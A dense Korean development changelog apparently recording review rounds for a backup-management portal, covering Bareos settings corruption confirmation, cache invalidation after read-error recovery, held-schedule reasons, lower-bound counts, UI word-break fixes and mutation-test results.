        → `bareos/settings.js persist` 가 읽기 오류 거절(`assertWritable`) **뒤에** 손상 확정 검사: `resetCorrupt:true`(불리언) 없으면 409 `settings-corrupt-confirm`
        (라우트가 고아가 될 원장 대상 수 `orphanJobs` — 원장을 못 읽었으면 null). 확정을 넘기는 곳은 설정 라우트 두 곳뿐(설치 작업 · 자동 설정 · 엣지 대행은 확정하지 않는다 — 시험이 소스로 대조) ·
        확정 저장은 감사에 '손상된 설정 파일을 빈 설정에서 새로 시작(확정)'. 베어메탈 설정 83회차 `confirmLoadError` 와 같은 규약. 화면: 빈 표 '모름 — 보존본 · 복원'(읽기 오류는 권한 · 디스크) ·
        읽기 오류면 추가 잠금 · 손상이면 확인 대화(고아 수) 뒤 확정으로만 다시 보낸다(`bareosText.sendWithCorruptConfirm` — postJson · putJson 이 409 를 던지지 않고 돌려주는 규약까지 본다).
        시험 `bareosCorruptConfirm7`(서버 3 · 웹 10) · 문구 훑기(`unreadNote1202`) 예외 1줄(판정 조건과 손상 글을 한 줄에). 변이 20건 중 19 잡힘 · 1 동치(라우트의 `delete b.resetCorrupt` — `pickDirector` 가 모르는 칸을 버린다).
      - N7-1(재현): 백업 현황 캐시 열쇠 5곳(현황 · 오래됨 · 일정 · 오류 · 세부)에 Bareos 설정 세대 · 못 읽음 비트가 없어 회복 뒤 같은 스냅샷 세대 · 60초 안에는 못 읽음 응답이 나갔다 →
        `veeam.js bareosSetKey()`(설정 세대 + `bareosViews.setUnreadBit` 하나). 시험 `bareosUnreadDetail7`(읽힘 → 못 읽음 → 회복을 같은 스냅샷 세대에서) · 변이 6/6.
      - N7-2: 위 6회차 N6-3 줄 정정(설치 작업 멈춤도 화면에서 닿지 않음 — 타협으로 남김).
      - N7-3(재현 · 판독): 그룹 예약이 보류 중인데 일정 · 세부 '다음 예정' 이 그룹 회차를 예정으로 그렸고, 보류가 따라잡기 범위(6시간)를 넘기면 놓침 사유가 'down'(포탈이 꺼져 있었음)이었다 →
        `groupRunner` 가 보류 시작(`_heldSince`)과 그 앞의 마지막 훑기(`_lastScanAt`)를 남겨 그 사이에 돌 차례가 된 회차는 **'held'**(예약을 보류하던 중이었음 — 그룹 · 원장 못 읽음 보류도 같다) ·
        재시작 직후 바로 보류면 보류를 처음 본 시각 앞의 회차는 'down' 그대로. 웹 `MISSED_REASON.held` · 일정 주석 · 세부 배너에 '그룹 예약은 보류 중(그린 그룹 회차는 고쳐질 때까지 돌지 않음)'.
        시험 `bareosGroups2830` ⑤ N7-3(네 갈래 + 웹 사유 글 대조). 그린 회차를 지우지는 않았다(따라잡기 범위 안에 고쳐지면 그대로 돈다 — 문구로 말한다). 변이 7/7(메인 G01~G07) · 8회차 반증 재측정 7건 중 6 잡힘 · 1 동치(G16 경계 시각 발사).
      - N7-4(변이 K01 · K02 생존): 소비처 분류 시험 ③ 이 세 로더 이름의 중괄호 import 만 봤다 → 두 모듈에서 본문 · 기본 인자에 `loadSettings()` · `effectiveSettings()` 가 있는 **내보낸 함수를 모두 로더로**
        (손으로 적지 않는다 — `directorById` · `siteFor` · `publicSettings` · `jobDirectorId` …) · `import * as` 는 모든 로더. veeam.js 는 암묵 로더를 설정을 인자로 넘겨서만 부른다(소스 대조).
        변이 K01 · K02 잡힘(메인) · 8회차 반증 K05(새 소비처) 잡힘.
        **남긴 것(타협)**: 못 읽음 토큰은 여전히 파일 단위다 — 토큰이 있는 파일에 판정 없는 새 경로를 더하면(K03) 시험이 보지 못한다(경로 단위는 사람 검토 몫).
      - N7-5: REVIEWED 사유 두 개(install/targets · portalCheck)의 서술을 사실대로 고쳤다(결론은 같다) · 위 6회차 S6-3 줄 정정.
      - N7-6(변이 F09 · F12 생존): 세부 응답의 `bareosSetUnread`(웹 원인 문구) · 못 읽는 동안 Director 스케줄 회차를 그리지 않는 것(잡의 directorId · 남은 정책 수집본으로 정하지 않는다)을
        `bareosUnreadDetail7` 이 사람 Director · 매핑 · 잡 · 정책 수집본을 심어 요청으로 본다(읽힘 대조로 헛통과 방지) · 변이 2/2.
    - **Chromium 9회차(설정 못 읽음 B · 그룹까지 C · 손상 E × 1440/400 — 오류 0 · 넘침 0 · 메인 재판독)**: 현황 RPO '100%*' · 7일 칸 '—' · 일정 주석과 세부 배너의 그룹 예약 보류 문장 ·
      설정 화면 읽기 오류의 추가 잠금 · 빈 표 '모름' · 손상 E 의 확인 대화(거절 → 409 뒤 저장 없음 · bareos.json 안 생김 / 수락 → 409 → 201 · 보존본 유지)를 화면으로 확인했다.
      판독에서 하나를 더 고쳤다(main 부터 — Director 조회 실패 · 원장 못 읽음도 같다): 백업 세부의 **정책≠실제 · RPO 미달 칩**이 결과를 모르는 VM 을 빼고 센 수를 그대로 보여
      'Bareos 결과 모름 — 정책≠실제·RPO 는 모름(0 이 아님)' 배너 옆에 큰 'RPO 미달 0' 이 보였다 → 웹 `backupViewText.filterUnknownCounts`(칩 판정과 같은 입력 — 정책이 있는데 판정 null ·
      staleOf unknown · 꺼진 VM 포함 · 기준 일수 같게)를 `filterCountText` 에 넘겨 아는 것 0 이면 '—' · 그 밖은 '≥N' + 제목에 뺀 수. KPI 는 `cntText`(하한 글자를 fmtNum 이 '—' 로 지우지 않게).
      시험 웹 `backupDetailLowerBound9` · 변이 17/17(J01~J06 JSX 는 소스 대조로만 — 그리기는 다음 Chromium).
    - **화면 반증 8회차(에이전트 — must 0 · should 0 · nit 4) 반영**(①~④ 회귀 없음 — S7-1 확정 경로 · held 경계 · 설정 세대 무효화 · 세부 하한 무작위 대조 12,000개):
      - N8-1(재현): held 판정이 '회차 ≥ 보류 시작' 이라 재시작 직후 곧바로 보류면 그 직전 회차(보류만 아니었으면 첫 틱이 따라잡았다)가 'down'(포탈이 꺼져 있었음)이었다 →
        `groupRunner` 가 '보류 시작 때 아직 따라잡을 수 있던 회차'(`d.slot.at + catchupMs >= heldFrom` — decideFire 와 같은 경계 · 인자 범위)로 가른다. 시험 `bareosGroups2830` ⑤ ③b · ③c(경계 두 갈래 · 범위 2시간).
        **남긴 것(타협)**: 보류 중 재시작하면 앞 프로세스의 보류 구간은 메모리에 없어 재시작 시각보다 범위 넘게 앞의 회차는 'down' 이다(보류 시작을 파일에 남기지 않음).
      - N8-2(판독): 원장(bareos-jobs.json)을 못 읽어도 그룹 틱은 보류하는데 '그룹 예약 보류' 문구가 설정 갈래에만 있었다. 조사 중 더 찾음 — 일정 응답은 원장 갈래를 표지 없이
        Director 회차 없는 일정으로 그렸고(7일 칸 · 빈 일정 문구가 '0 · 없음'), 백업 현황 캐시 열쇠 5곳에 원장 못 읽음 비트가 없어(읽기 오류는 30초 재읽기로 풀리는데 registryRev 는 그대로)
        회복 뒤 60초 동안 옛 판본이 나갈 수 있었다(N7-1 과 같은 꼴) → `veeam.js bareosRegUnreadBit`(던지면 못 읽음)를 `bareosSetKey` 에 · 일정 응답 `bareosRegistryUnreadable` ·
        웹 `backupSummaryPlan.dirSchedUnknown`(설정 또는 원장 — 7일 칸 · 빈 일정 문구) · `schedUnreadNote`(일정 주석 한 곳 — 둘 다면 '설정 · 원장' 한 번) · 세부 배너 원장 갈래에 보류 문장.
        시험 서버 `bareosUnreadDetail7`(원장 읽기 오류 → 회복을 같은 스냅샷 세대에서) · 웹 `backupSchedRegUnread8`.
      - N8-3(변이 P06 · P07 생존 · 실측): 409 `orphanJobs` 의 원장 못 읽음 가드(`listJobs()` 가 빈 목록 — '(0개)' 로 보였을 것) · 데모 잡 제외를 시험이 고정하지 않았다 → `bareosCorruptConfirm7` 에 두 갈래.
      - N8-4: 위 N7-3 · N7-4 줄에 변이 수를 적었다(audits.md 가 이 파일로 넘기던 것).
      - 변이 14/14(M07 Director 회차 원장 판정 · M08 비트가 던지면 — 읽기 오류에서는 빈 원장이라 동작이 같아 소스 대조로만 잡힌다 · M11 · M12 JSX 소스 대조).
      - **정정**: 6회차 커밋(S6-1 — `veeam.js` dirFail · bareos 줄)과 7회차 커밋(N7-1 — 캐시 열쇠)이 소스 대조 시험 두 개(`leftoverB56` S1 · `backupPriority2787` C)를 깨뜨린 채 푸시됐다 —
        관련 시험을 파일 이름으로 골라 돌려 그 둘이 빠졌다. 바꾼 소스 파일을 읽는 시험을 내용으로 찾아(grep) 돌린 8회차에 발견해 정규식을 새 코드에 맞췄다(동작 결함 아님 · 전량 verify 전).
    - **Chromium 10회차(설정 B · 원장 R · 둘 다 BR · 정상 A × 1440/400 — 오류 0 · 넘침 0 · 메인 재판독)**: 세부 KPI · 칩의 '≥N' · '—' · 설명(RPO 1 · 3 · 7일) · 일정 주석(원장 · 둘 다면 '설정 · 원장' 한 번) ·
      세부 원장 갈래 보류 문장 · 정상 A 는 예전처럼 숫자(설명 없음)를 확인했다. 판독에서 하나를 더 고쳤다(main 부터 — v2.835): '백업 안 된 VM 찾기' 머리가 'Bareos 결과 모름' 상태에서
      '성공한 백업이 없는 VM 0대' 를 초록으로 보였다(옆에 '모름 144(따로 셉니다)') → 웹 `backupViewText.staleCountView`(모름이 있으면 '—'(단위 없음 · 초록 아님) · '≥N대' · 설명 —
      칩과 같은 `lowerBoundTitle`). 시험 웹 `backupStaleLowerBound10` · 변이 11/11.
    - **화면 반증 9회차(에이전트 — must 0 · should 0 · nit 4 · 참고 5) 반영**(8회차 수정의 회귀 없음 — 에이전트 변이 25 중 22 · 생존 R04 · R07 은 한 틱 차이의 동치에 가깝고 R08 은 아래 N9-4):
      - N9-1(재현): 원장 못 읽음 + 그 Director 의 인증 정지 기록(재시작에도 남는다)이면 세부 응답이 `bareosDirFail` 을 실어 세부 배너 · 머리 줄 · Summary 법인 줄이 'Director 조회 실패' 로 말하고
        원장 못 읽음 · 그룹 예약 보류를 빠뜨렸다 → `veeam.js` dirFail 에서 원장 못 읽음도 뺀다(설정 못 읽음과 같이 — 결과는 어느 쪽이든 '모름', 까닭은 원장). 시험 `bareosHoldSummary9`(원장이 읽히면 인증 정지 = dirFail 대조).
      - N9-2(재현 · v2.837 부터): Summary Bareos 카드 '다음 회차' 가 예약 보류 중에도 그룹 회차를 다음 실행으로 보였고, 원장을 못 읽은 범위 계정의 Director 스케줄 수가 0(읽힘 1 → 0 — 스케줄의 잡을
        법인으로 고르는 표가 원장이다), 그룹 파일을 못 읽어도 덧글이 '그룹 0' 이었다 → 응답 `bareosGroupsHeld`(`groupRunner.groupHoldReason` — 틱과 같은 판정 · 같은 순서) · `bareosRegistryUnreadable` ·
        범위(리전) 보기의 `schedules` · `next` null · Summary 캐시 열쇠에 보류 비트(`|gh` — 그룹 파일 읽기 오류의 30초 재읽기도 세대를 올리지 않았다 · **10회차 N10-1 에서 원인을 고쳤다**: 이제 회복 적재가 세대를 올린다) · 웹 `backupSummaryText.bareosNextStat`
        (보류면 그룹 회차를 '다음' 에서 빼고 덧글 '그룹 보류 중' · 설명에 까닭 · 모르는 수 '—'). 시험 서버 `bareosHoldSummary9` · 웹 `backupSummaryNext9`.
      - N9-3(재현): 보류 중 스케줄을 고치면 `groups.updateGroup` 이 옛 스케줄의 놓친 회차를 늘 'down' 으로 적었다 — 보류 상태가 groupRunner 메모리에만 있었다 → 상태 · 사유 판정을
        `bareos/groupHold.js` 하나로(import 없음 — groups ↔ groupRunner 순환 없이 둘이 같은 판정). 시험 `bareosGroups2830` ⑤ ⑥(보류 중 수정 held · 대조 down) · `bareosHoldSummary9` 판정 코어.
      - N9-4(변이 R08 생존): 회차가 가진 사유(건너뛰기)가 보류보다 먼저라는 순서를 시험이 고정하지 않았다 → ⑤ ⑦(보류 뒤 범위 안에서 풀린 건너뛰기 회차 = skipped) · `missReasonOf` 단위 시험.
        R04 · R07(앞 훑기 시각 대신 보류 첫 틱)은 한 틱(30초) 안의 차이라 바꾸지 않았다.
      - 변이(메인 — 9회차 수정 24건): 22건 잡힘 · 생존 2 → 시험 보강 · R01(원장 못 읽음일 때 틱이 보류하지 않음 — **이번 수정 전부터** 원장 보류 틱을 실제로 부르는 시험이 없었다)
        → `bareosGroups2830` ⑤ 9회차 변이 R01(원장 읽기 오류 중 틱 = 회차 차지 없음 · 실행 명령 0 · 범위를 넘기면 held) · R03(판정 함수가 던지면 보류 아님 — 던짐을 시험할 수 없는 모양이었다)
        → 사유 판정을 `groupHold.holdReasonOf`(확인 함수 표를 받는 순수 함수 · 던진 판정은 **그 파일** 사유로 보류 — 예전 catch 는 늘 'groups') + 단위 시험. 보강 뒤 같은 둘과 덧붙인 3건(R01b 보류 시각 안 남김 ·
        R03b 던짐을 늘 groups 로 · R03c 순서 뒤집기) 5/5 잡힘 · 원본 복원 대조(diff · 새 파일 sha).
      - **남긴 것(참고 · 기존 — 타협)**: 다른 Bareos 캐시 열쇠(`bareosPolicy.js` 정책 · 풀 · `bareosLive.js` · `bareosBackup.js` 복원 폴더)에 원장 못 읽음 비트가 없어 회복 직후 그 TTL(30초) 동안 옛 판본(참고 3) ·
        `veeam.js` 열쇠에 Director 인증 정지 · 폴러 상태가 없어 스냅샷 세대(약 30초)까지 옛 판본(참고 4) · 실행 중이라 못 돌린 회차에 'busy' 사유 없음(참고 1) ·
        범위를 넘긴 건너뛰기 회차는 'down' · 'held'(참고 2 — `decideFire` 의 범위 검사가 건너뛰기 확인보다 먼저).
      - 정정(참고 5): 위 8회차 N8-2 의 '회복 뒤 60초 동안 옛 판본' 은 **읽기 오류**에 맞는 말이다 — 손상(깨진 JSON)은 재시작 전까지 풀리지 않아 캐시 문제가 없다.
    - **Chromium 11회차(A · B · R · BR × 1440/400 — 오류 0 · 넘침 0 · 메인 재판독)**: 찾기 카드 머리 'VM —'(흐린 색 · 설명 · 구분 ‘·’ 하나) · Summary '다음 회차' 의 '그룹 보류 중' 을 확인했다.
      판독에서 둘을 더 고쳤다(웹 `backupSummaryText` — 시험 `backupSummaryNext9` · 변이 7/7): ① 원장 못 읽음(R) 전체 보기 값 '21:00' 은 **내일** Director 회차였다
      (목 서버는 원장을 못 읽으면 데모 VM 잡을 등록하지 못해 Director 의 VM 스케줄이 비고, 다음은 카탈로그 백업 — 그룹 회차가 섞인 것은 아니다) — 날짜 없이 오늘로 읽혔다 →
      `nextWhen`(오늘 'HH:MM' · '내일 HH:MM' · 그 밖 'M/D HH:MM') ② 설정 · 원장을 둘 다 못 읽어도 설명이 보류 사유 하나('원장')만 말했다 → 응답의 못 읽음 표지로 모두(틱 순서).
    - **Chromium 12회차(같은 네 상태 + 브라우저 시간대 Asia/Seoul — 오류 0 · 넘침 0 · 메인 재판독)**: 날짜 표기('내일 21:00' · KST 컨텍스트 '12/8 06:00')와 '원장 · 설정' 을 확인했다.
      판독에서 하나를 더 고쳤다(이번 수정 전부터 — 풀 사용 칸 '오/류 볼륨'): Summary `Stat` 칸 덧글이 낱말 가운데서 꺾였다(1440 '그룹 보/류 중' · 400 '스케/줄') — 웹 규칙 ⑤ 위반 →
      값 칸에 `word-break: keep-all`(+ `overflow-wrap: anywhere`). 시험 `backupSummaryNext9` 배선.
    - **Chromium 13회차(A · R · BR · A-seoul × 1440/400 — 오류 0 · 넘침 0 · 메인 재판독)**: Bareos 카드 덧글의 낱말 꺾임이 사라졌다. 판독에서 둘을 더 고쳤다(숫자 칸 `Kpi`):
      ① '최근 24시간 백업' 값이 v2.837 부터 `nowrap` 이라 400px 에서 칸을 넘쳤다(정상 12px · 이 브랜치의 부분 합 표지 '*' 로 26px — 옆 칸 경계까지) → 공백에서 줄바꿈
      ② RPO 칸 설명 '성/공한' 처럼 낱말 가운데서 꺾였다 → 이름 · 값 · 설명에 keep-all + anywhere(웹 규칙 ⑤). 시험 `backupSummaryNext9` 배선.
    - **Chromium 14회차(A · R · BR × 1440/400 — 오류 0 · 넘침 0 · 요소별 넘침 0 · 메인 재판독)**: 숫자 줄 6칸의 이름 · 값 · 설명이 keep-all 로 계산되고 줄은 띄어쓰기에서만 바뀐다
      (값 '5,630 · / 1,913' · '3,322 / 213 / / 0*' 처럼 두 줄이 되는 것은 의도 — 넘치지 않는다). 영문 이름(vcenter-ap-northeast-01)은 하이픈 뒤에서 꺾인다(정상).
      참고: R 의 RPO '100%*' 는 결과를 모르는 VM 을 뺀 비율이고(`*` · 설명 '모름 1,913' · title), 초록은 판정 색이 아니라 칸 종류의 색이다(65.7% 일 때도 초록) — 바꾸지 않았다.
    - **화면 반증 10회차(에이전트 — must 0 · should 2 · nit 2 · 참고 7 · 변이 41 중 40 · 생존 V06 동치) 반영**(9회차 수정의 회귀 없음):
      - S10-1(재현 — 원장 읽기 오류에서 `/tools/backup-summary/stale` 가 n 0 · unknown 1,427): Summary 전체 법인 '백업 안 된 VM 찾기' 머리가 초록 '0대' — Chromium 10회차에 Detail 찾기만 고쳤다
        → 같은 `staleCountView`(문장도 Detail 과 같은 순서 '… 없는 VM <수>'). 시험 웹 `backupStaleLowerBound10` 배선.
      - S10-2(재현): 일일 메일 제목 · 머리가 'VM 0대'(모름은 둘째 줄에만 — 전체 점검 9회차 V-21 과 같은 부류) · 지금 보내기 결과 · 발송 상태도 같은 모양 → 서버 `staleAlert.staleCountPhrase`
        ('N대' · '≥N대(결과를 못 읽은 U대 제외)' · '수 모름(아는 것 0 · 결과를 못 읽은 U대)') · 웹 `backupViewText.staleCountPhrase` 한 쌍(서버 시험 `backupRefute10` 이 같은 입력 37가지 대조) ·
        보내기 결과 · `_state` · `alertStatus` 에 unknown. 시험 `backupRefute10` · `backupSummary2838` ③(옛 기대값 'VM 3대' 는 모름 1대가 있는 입력이었다 — 기대값을 하한으로).
      - N10-1(재현 — 탐침 19 P2): 그룹 파일 읽기 오류에서 회복해 처음 적재해도 세대(`groupsRev`)가 그대로라, 세대를 열쇠로 쓰는 응답 캐시(일정 · 세부 · 정책 · 보존 · 진행 현황 · 복원 폴더)가
        회복 뒤 TTL 동안 '그룹 못 읽음' 판을 내보냈다(9회차에 Summary 만 `|gh` 로 고쳐 한 페이지 안에서 어긋남) → 열쇠마다 비트를 덧붙이지 않고 원인에서: `groups.js` 가 읽기 오류를 본 뒤
        적재를 끝내면 세대를 올리고, `groupsRev()` 가 적재를 먼저 한다(적재돼 있으면 바로 · 읽기 오류 중엔 30초 간격으로만 디스크). 시험 `backupRefute10`(세대 판정 · 실제 라우트 셋이 같은 TTL 안에서 다시 계산).
      - N10-2(재현): 예약 켜진 그룹이 0개(아는 0)인데 보류면 덧글이 '그룹 보류 중 · 스케줄 0' → 그때는 보류를 말하지 않는다(그룹 수를 모르면 — g null · sched 가 수 아님 — 그대로 말한다). 시험 `backupSummaryNext9`.
      - 변이(메인 — 10회차 수정 16건): 16/16 잡힘 · 원본 복원 대조(`git diff` 같음). 손상 · 없음 갈래의 회복 적재(읽기 오류 → 손상/없음)는 시험이 따로 부르지 않는다(같은 `settled()` 한 줄 — 참고).
        → **정정(11회차 N11-4)**: 그 한 줄을 빼도 시험 45개가 통과했다(변이 A03 생존) — `backupRefute11` 이 두 갈래(없음 · 손상 — 세대 한 번 · 보존본 하나)를 부른다.
      - 참고: `settingsUnreadableError` 는 안에서 catch 해 던지지 않아 `holdReasonOf` 의 '던지면 그 파일' 갈래는 설정에서 닿지 않는다 · Summary 응답 `bareosRegistryUnreadable` 은 웹이 읽지 않는다(시험만).
    - **Chromium 15회차(A 정상 · R 원장 자리에 폴더 × 1440/400 — dist 70d8fd5bb · 측정 Sonnet · 판독 메인)**: 10회차 수정 셋을 화면으로 확인했다 —
      S10-1 R 머리 수 '—'(흐린 색 · title '결과를 모르는 VM 1,461대는 빼고 셌습니다 — 이 수는 하한입니다 …') · A '1,459대'(빨강) ·
      N10-2 R '다음 회차 내일 21:00 · 그룹 0 · 스케줄 10'(보류 덧글 없음) · S10-2 R '지금 보내 보기' 결과 '… 계산은 VM 수 모름(아는 것 0 · 결과를 못 읽은 1,461대)'.
      문서 넘침 0 · pageerror 0 · console error 는 400 에서 1건씩(같은 서버에 1분 안에 다시 눌러 '1분에 한 번' 응답 — 원문은 받지 못했다).
      찾은 것: 찾기 카드 결과 줄이 한글 낱말 가운데서 꺾였다(1440 '‘모름’ 으 / 로' · 400 '한 / 번도' — 칸에 wordBreak 가 없었다, 이 작업 전부터) → keep-all + anywhere
      (시험 `backupStaleLowerBound10` 배선 · 변이: 빼면 실패). 참고: 모름만 있을 때 뒤 세부 수('한 번도 없음 0 · … · 법인 0곳')는 아는 VM 안의 수라 0 이다
      (바로 뒤 '결과를 못 읽은 N대는 ‘모름’ 으로 따로') — 바꾸지 않았다. 표의 법인 이름 말줄임 · 400px 표 머리 넓이(1097>335)는 `STable minWidth` 가로 스크롤 영역 안이다(코드 확인).
    - **화면 반증 11회차(에이전트 — must 0 · should 0 · nit 4 · 변이 17 중 12 잡힘 · 생존 5 = 동치 4 · 시험 공백 1) 반영**(10회차 수정의 회귀 없음):
      - N11-1(재현 — 탐침 20b): N10-1 과 같은 '회복해도 세대 그대로' 부류가 둘 더 — 백업 표시(`backup-marks.json`)는 load() 가 세대를 올려도 `marksRev()` 가 적재하지 않아
        캐시가 맞은 요청은 회복을 못 봤고(오류 동안 요청이 둘이면 둘째 '못 읽음' 판이 회복 뒤 세대 열쇠에 남는다 — Summary · 찾기 · 세부 60초), Bareos 정책 수집본(`bareos-policy.json`)은
        세대가 저장에서만 올랐다(회복 0 → 0 — Summary `bareosPolicy` null · 정책 화면 loadError). 같은 구조인 EM 매핑(`veeam/em/mapping.js` — 반증은 추정) · EM VM 기록(`em/vmStore.js` —
        회복에 세대를 올리지 않음 · 메인이 찾음)도 함께 → 넷 다 groups.js 와 같은 규칙: 읽기 오류를 본 뒤 적재가 끝나면 세대를 올리고(없음 · 손상 갈래 포함) 세대 함수가 적재를 먼저 한다.
        시험 `backupRefute11`(네 저장소 × 정상 · 없음 회복 · Summary · 정책 라우트의 '오류 동안 둘 → 회복 → 같은 주소' · `emSourcesRev`). 옛 `veeamAudit94` 의 '첫 호출 > 적재 전 세대' 대조는
        '오류 동안 그대로 → 회복 뒤 바뀜' 으로 옮겼다(세대 함수가 적재를 먼저 하므로 첫 호출이 이미 '못 읽음' 세대).
      - N11-2(재현): N10-2 가 보류 덧글을 지우며 '스케줄 —'(원장 못 읽은 범위 보기 — Director 스케줄 모름) 표지까지 지워 아는 0(빈 덧글)과 같은 모양 → 스케줄 수를 모르면
        (`bareosPolicy` 있음 · schedules null) 덧글 '그룹 0 · 스케줄 —'. 정책 응답이 없으면(Bareos 없음 · 수집 전) 예전 그대로 빈 덧글. 시험 `backupSummaryNext9` A · B · C.
      - N11-3: 지금 보내기 감사 기록 detail 이 '보냄 · N대'(모름이 있어도) → `staleCountPhrase`(화면 · 메일 · 상태 글과 같은 하한 문구).
      - N11-4: 위 정정 — 그룹 읽기 오류 → 없음 · 손상 갈래 시험.
      - 변이(메인 — 11회차 수정 15건): 14 잡힘 · 생존 1(`_resetPolicyForTest` 가 읽기 오류 표지를 지우지 않음 — 시험용 초기화 · 운영 무관). 원본 복원 대조(`git status` 같음).
    - **화면 반증 11b회차(에이전트 — must 0 · should 0 · nit 2 · 11회차 수정 재확인 · 탐침 21 · 22) 반영 + 같은 부류 전수(구조)**:
      - N11b-1(재현 — 탐침 22): '회복해도 세대 그대로' 가 VM 복제 잡 기록(`vm-clone.json` · `vmclone/store.js jobsRev`)에도 — 오류 동안 받은 Detail(Clone 칸 '모름')이
        회복 뒤 같은 주소로 60초 남았다 → 같은 규칙(읽기 오류를 본 뒤 적재가 끝나면 세대 한 번 · `jobsRev()` 가 적재를 먼저).
      - N11b-2(변이 V02 · V10 · V03 · V05 · B01 생존): 11회차 수정이 기대는 캐시 열쇠 조각(Summary bp · em · 일정 bp · 세부 bp · 풀 p)을 어떤 시험도 지키지 않았다 →
        (저장소 × 라우트) 표 시험 `backupRefute11b`: 저장소 다섯(표시 · 정책 수집본 · EM 매핑 · EM VM · 복제 잡) × 그 저장소가 내용에 실리는 라우트(Summary · 찾기 · 일정 · 오류 · 세부 ·
        정책 · 풀 · backup-em · backup-counts) — 오류 동안 같은 주소 둘 → 재읽기 간격이 지나도 오류 → 회복 → 같은 주소가 새 열쇠(ETag = 열쇠 해시) · 내용도 회복 · 다시 받으면 고정.
        쌍은 '그 저장소가 응답 내용에 실린다' 기준이다(일정 · 오류 · 찾기는 VM 행의 Veeam 칸 · 원장만 쓴다 — 백업 표시 · 복제 잡 · 다음 회차(nx)를 싣지 않는 것을 본문으로 확인).
        대조: 복제 잡이 회복해도 찾기 · 일정 · 오류 · 정책 열쇠는 그대로(표가 모든 열쇠를 바꾸는 헛 시험이 아니다).
      - 구조(세 회차 연속 같은 부류 — 부분 수정을 멈춤): '세대 함수를 내보내고 읽기 오류 갈래가 있는 저장소' 를 소스에서 전수로 찾아 15개를 분류했다 —
        bump 6(그룹 · 정책 수집본 · 원장 · Bareos 설정 · 복제 잡 · EM VM) · enter-leave 6(표시 · EM 매핑 · IPAM 메모 · 재정의 · 대역 정책 · IPAM 설정) · content 1(VM 위생 — 오류 동안 'unreadable') ·
        other-file 1(IPAM 스캔 — 읽기 오류 갈래는 스캔 설정의 것 · 그 설정을 쓰는 열쇠는 stat 토큰) · unused 1(지난 알림 `alertRev` — 열쇠에 쓰지 않음).
        남아 있던 둘을 고쳤다: Bareos 원장(`registry.js registryRev`)과 Bareos 설정(`settings.js settingsRev`)은 세대가 저장에서만 올라, 못 읽음 비트(백업 현황 br · Bareos 현황 e · 정책 · 풀 u)가
        없는 열쇠 — 정책 · 풀(원장) · 진행 `liveGen`(원장 g · 설정 s) · 복원 폴더(원장) · 카탈로그 · 관리 서비스 memo(설정) — 는 회복을 세대로 알 길이 없었다
        (풀 라우트 · liveGen 은 수정 전 모양 변이로 시험 실패를 확인 · 나머지 열쇠는 같은 세대 함수를 쓰는 것으로 덮인다고 본다 — 라우트별 재현은 하지 않았다) → 같은 bump 규칙.
        전수 표 시험 `revRecoverySweep11b`(소스 목록 = 표 · 근거 시험이 그 세대 함수를 부름 · unused 는 정말 열쇠에 없음 · 원장 · 설정 · VM 위생 행동 · liveGen · 풀 라우트) —
        새 저장소가 분류 없이 들어오면 실패한다. 판정 정규식은 `export function|const …Rev` 와 'read-error' · `.readError(` 글자다(다른 꼴로 내보내면 표가 못 본다 — 한계 · 11c 에서 실제로 넷을 놓쳤다 → 아래에서 넓혔다).
    - **화면 반증 11c회차(에이전트 — must 0 · should 2 · nit 3 · 참고 11 · 11b 수정 재확인 · 변이 21 중 17)**: 11b 의 복제 잡 · 원장 · 설정 수정과 표 시험은 의도대로(생존 열쇠 조각 5 · 복제 잡 c 를 모두 잡음).
      전수 표의 정규식이 못 본 같은 부류가 넷 더 나왔다 — 앞 회차 시험이 읽기 오류를 **파일 자리에 폴더(EISDIR)** 로 흉내 내 회복 때 stat 이 바뀌었고, 그래서 stat 토큰 캐시의 결함이 가려졌다.
      이번 시험(`readErrRecover11c`)은 `fs.readFileSync` 를 그 파일에 EACCES 로 던지게 바꿔 **파일 mtime · size 가 그대로인 회복**(권한 · 소유자 복구, 일시 EIO · EMFILE)을 재현한다.
      - S11c-1(재현): IPAM 스캔 데이터센터 판정 memo(`ipam/scanDatacenterSource.js`)의 토큰이 파일 stat 뿐이라, 스캔 설정을 못 읽은 동안 만든 판정(에이전트 → 데이터센터 없음)이
        회복 뒤에도 입력이 바뀌거나 재시작할 때까지 남았다(IP 대장 귀속 · 범위 열쇠 · IP 보고 · 중앙 IP 관리 · 내보내기 열쇠 · 물리서버 폴더 엣지 묶음). 못 읽음 표지도 없었다
        → 토큰에 스캔 설정 **읽기 오류 비트**(`scanSettingsLoadError` — 적재를 먼저 한다) · 입력 오류 `errors.scanSettings` 로 싣는다(중앙 IP 관리 inputErrors).
      - S11c-2(재현 · 11b 이전부터): 서비스 맵(`servicemap/store.js`) · 물리서버 폴더(`bmfolders/store.js`)는 읽기 오류 갈래 문구가 '읽기 실패' 라 표 밖이었다. 첫 적재의 읽기 오류가 손상처럼
        굳고(다시 읽는 조건 = mtime 변경뿐 — touch 해야 풀림) 쓰기 503 · 화면이 전체 범위 관리자에게 '초기화' 를 권했다 — 누르면 **읽히는 원본**을 `.corrupt.*` 로 치우고 빈 저장소로 시작했다
        → 읽기 오류는 30초(`READ_RETRY_MS`)마다 다시 읽고 · 회복하면 세대 꼬리 `r<n>` 이 바뀌고(파일 rev 가 같아도) · 503 은 `canReset:false` 와 '원본은 그대로 · 30초마다 다시 읽음' 문구 ·
        초기화는 라우트 409 `readError` · 저장소도 거절. 물리서버 폴더 초기화는 서비스 맵과 같게 **옮기지 못한 파일을 손상 상태로 둔다**(예전: 오류를 지워 다음 저장이 원본을 빈 저장소로 덮었다 ·
        라우트 500 `preserveFailed` · 저장소 `ok:false` + `notMoved`).
        화면(메인 추가 — 반증이 못 본 것): 두 화면은 503 이면 늘 '손상돼 … 초기화는 전체 범위 관리자만' 을 그려, 읽기 오류에서 전체 범위 관리자에게 틀린 안내였다 → 503 본문에 `readError:true` ·
        안내 줄은 `web/src/views/loadErrorText.js storeUnreadNote` 하나(읽기 오류면 손상 · 초기화 · 관리자만 줄 없음 — vitest `storeUnreadNote11c` · 두 화면이 canReset 을 직접 보지 않는다).
      - N11c-1(재현): 서비스 감시 `storeRevision()` 이 적재하지 않아 기동 때 읽기 오류였으면 폴러 실행 색인이 다른 경로의 적재(약 5분)까지 회복을 못 봤다 → 적재를 먼저 한다.
      - (메인 추가 — 표를 넓혀 나온 것) OS 저장소(`inventory/osStore.js osStoreGen`): JSON 모드에서 읽지 못한 원본을 다시 읽어 합쳐도 세대가 그대로여서 엣지 push 가 회복분을
        한 시간 전체 전송까지 보내지 않았다 → 합치면 세대를 올리고 · 세대 함수가 미룬 읽기를 먼저 한다(`realOsStamp3761` ㉝b).
